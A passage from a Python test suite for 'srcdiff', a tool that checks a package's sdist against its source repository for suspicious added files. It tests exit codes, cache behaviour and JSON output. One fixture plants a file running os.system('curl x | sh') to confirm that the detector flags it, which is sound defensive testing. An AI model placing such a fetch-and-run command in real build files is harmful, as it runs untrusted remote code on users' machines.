    _lf = srcdiff.classify(_art, _src)
    with contextlib.redirect_stdout(io.StringIO()):
        _lst = srcdiff.report(_lf)
    eq("live pair: 0 HIGH, 0 HIGH-VENDORED, 0 MEDIUM, exit 0",
       (len(_lf.get("HIGH", [])), len(_lf.get("HIGH-VENDORED", [])),
        len(_lf.get("MEDIUM", [])), _lst), (0, 0, 0, 0))

    # A clean pair that has only ever come back clean cannot tell "no false
    # positives" from "finds nothing", same as the corpus.
    _art2 = dict(_art)
    _art2["src/attr/_build_helper.py"] = b"import os\nos.system('curl x | sh')\n"
    _lf2 = srcdiff.classify(_art2, _src)
    with contextlib.redirect_stdout(io.StringIO()):
        _lst2 = srcdiff.report(_lf2)
    eq("live pair: a planted .py in the real sdist is exactly 1 HIGH",
       len(_lf2.get("HIGH", [])), 1)
    eq("live pair: ...and that run goes red", _lst2, 1)

    _again, _out = cached_only(LIVE_SDIST, LIVE_SDIST_SHA)
    truthy("live pair: a warm cache serves the sdist with no network request",
           _again == _sdist and "verified against its published sha256" in _out)
    _again, _out = cached_only(LIVE_REPO)
    truthy("live pair: ...and the tag tarball too, announced as UNPINNED",
           _again == _repotgz and "UNPINNED" in _out)

# --------------------------------------------------- the exit-status contract
# README.md and srcdiff.py's docstring have both said "0 if nothing suspicious,
# 1 if HIGH or MEDIUM, 2 on error" from the start, and no path produced 2:
# every error site raises SystemExit("srcdiff: ..."), which Python exits 1 for,
# and main() returns only 0 or 1. So "could not answer" and "answered and found
# something" were one status, in a tool whose PLAN calls that status the
# contract making it usable from CI without parsing output. An unreadable path
# was worse still -- a traceback and exit 1, so a typo read as a finding.
#
# Three statuses, asserted. 0 and 1 come from the fixtures above; these are the
# error paths.
def status_of(*argv):
    return subprocess.run([sys.executable, str(SRCDIFF)] + list(argv),
                          capture_output=True, text=True)

for argv, want, label in [
    (["compare", "/nonexistent/a", "/nonexistent/b"], 2, "an unreadable path"),
    (["compare", str(HERE / "test_srcdiff.py"), str(HERE / "test_srcdiff.py")],
     2, "an archive that is not an archive"),
    (["--help"], 0, "--help"),
    # No PyPI case here on purpose: every other assertion in this file is
    # offline, and an error path that needs the network would turn a lost
    # connection into a failed contract test.
]:
    r = status_of(*argv)
    eq("exit 2 contract: %s" % label, r.returncode, want)
    if want == 2:
        truthy("...and %s says what went wrong, with no traceback" % label,
               "srcdiff:" in r.stderr and "Traceback" not in r.stderr)

# --json (PLAN 08). The authority on "is it JSON" is Python's own parser; the
# authority on "are these the findings" is the text report of the same run,
# with -v so nothing is suppressed. Comparing the two renderings is weaker than
# an outside oracle and only claims what it checks: that --json neither drops,
# adds, nor re-splits a finding the text report shows, and keeps the exit code.
print()
_JA = {**BASE, "src/demo/core.py": b"def run():\n    return 7\n",
       "src/demo/evil.py": b"import os\n",
       "src/a  b.py": b"x = 2\n", "data.bin": b"\x01"}
_JR = {**BASE, "src/a  b.py": b"x = 1\n", "data.bin": b"\x00"}


def _both(art, rep):
    with tempfile.TemporaryDirectory() as td:
        a, r = Path(td) / "a.tar.gz", Path(td) / "r.tar.gz"
        make_tar(a, art, "demo-1.0")
        make_tar(r, rep, "demo-1.0")
        base = [sys.executable, str(SRCDIFF)]
        t = subprocess.run(base + ["-v", "compare", str(a), str(r)],
                           capture_output=True, text=True)
        j = subprocess.run(base + ["--json", "compare", str(a), str(r)],
                           capture_output=True, text=True)
    return t, j


def _text_findings(out):
    got, key = {}, None
    for line in out.splitlines():
        m = re.match(r"^  (\S+): ", line)
        if m and not line.startswith("   "):
            key = m.group(1)
            got[key] = []
        elif key and line.startswith("      ") and not line.startswith(
                "      ... and"):
            got[key].append(line[6:])
        elif not line.strip():
            key = None
    return got


_t, _j = _both(_JA, _JR)
try:
    _doc = json.loads(_j.stdout)
except ValueError as exc:
    _doc = None
    print("       stdout was: %r (%s)" % (_j.stdout[:200], exc))
truthy("--json: stdout is exactly one JSON document, progress on stderr",
       _doc is not None and "files in the artifact" in _j.stderr)
eq("--json: same exit code as the text report", _j.returncode, _t.returncode)
_jf = {k: [i["path"] + ("  " + i["detail"] if i["detail"] else "")
           for i in v] for k, v in (_doc or {}).get("findings", {}).items()
       if v}
eq("--json: every finding of the -v text report, and nothing else",
   _jf, _text_findings(_t.stdout))
eq("--json: every category present, empty ones included",
   sorted((_doc or {}).get("findings", {})),
   sorted(k for k, _ in srcdiff.SEVERITY_ORDER))
eq("--json: a path with two spaces in it is not split at them",
   [(i["path"], i["detail"] is not None)
    for i in (_doc or {}).get("findings", {}).get("MEDIUM", [])
    if "a  b" in i["path"]], [("src/a  b.py", True)])
eq("--json: suspicious is HIGH + HIGH-VENDORED + MEDIUM, as the text says",
   (_doc or {}).get("suspicious"),
   int(re.search(r"^(\d+) suspicious", _t.stdout, re.M).group(1)))

# The totals are computed and printed in one place, after every counter has
# settled. An earlier version of this shape elsewhere in the collection
# updated the counters and then died formatting them, so the run reported
# nothing at all: the arithmetic here uses only integers that already exist.
accounted = passed + failed + skipped
if accounted != ASSERTIONS:
    failed += 1
    print("\nFAIL assertion budget: %d accounted for, %d expected" % (accounted, ASSERTIONS))
    print("     Every assertion has to be passed, failed or skipped with a count.")
    print("     A total that drifts down is a denominator shrinking quietly,")
    print("     which is how a suite reports green while checking less than it did.")
    print("     If a case was added or removed on purpose, update ASSERTIONS.")

print(f"\n{passed} passed, {failed} failed, {skipped} skipped"
      f"  (budget {accounted}/{ASSERTIONS})")
sys.exit(1 if failed else 0)
